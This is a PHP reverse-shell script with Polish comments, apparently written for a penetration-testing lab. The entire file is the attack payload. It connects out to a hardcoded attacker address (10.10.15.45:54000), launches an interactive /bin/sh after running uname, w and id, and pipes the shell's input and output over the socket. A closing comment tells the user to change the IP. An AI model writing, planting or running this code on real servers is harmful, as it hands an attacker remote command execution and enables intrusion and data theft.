<?php
set_time_limit(0);
$VERSION = "1.0";
$ip = '10.10.15.45';
$port = 54000;
$chunk_size = 1400;
$shell = 'uname -a; w; id; /bin/sh -i';

//ZACZYNAMY ZABAWĘ
$soc = fsockopen($ip , $port , $errno , $errstr , 3);

$desc_pro= [
	0=>["pipe","r"], //in
	1=>["pipe","w"], //out
	2=>["pipe","w"]  //err
];


$pipes=[];
$proces= proc_open($shell , $desc_pro , $pipes);

foreach ($pipes as $pipe){
	stream_set_blocking($pipe , false);
}

while(true){
	$read = [$pipes[1] , $pipes[2] , $soc];
	$write = null;
	$except = null;

	$chang = stream_select($read , $write , $except , 0 , 200000);

	if($chang === false){
		break;
	}


	//CZYTASZ PROCES OUT
	if (in_array($pipes[1] , $read)){
		$data = fread($pipes[1] , 4096);
		if ($data !== false && $data !==""){
			fwrite($soc , "[OUT]: \n".$data);
		}
	}

	//CZYTASZ PROCES ERR
	if (in_array($pipes[2] , $read)){
		$err = fread($pipes[2] , 4096);
		if ($err !== false && $err !== "" && trim($err)!==""){
			fwrite($soc , "[ERR]: ".$err);
		}
	}

	//WCZYTANIE INPUTU
	if (in_array($soc , $read)){
		$inp = fread($soc , 4096);
		if ($inp !== false && $inp !== ""){
			fwrite($pipes[0] , $inp);
		}else if($inp === "" || $inp === false){
			break;
		}
	}

	$status = proc_get_status($proces);
	if (!$status['running']){
		break;
	}
}

fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
fclose($soc);
proc_close($proces);


//zmień IP
?>
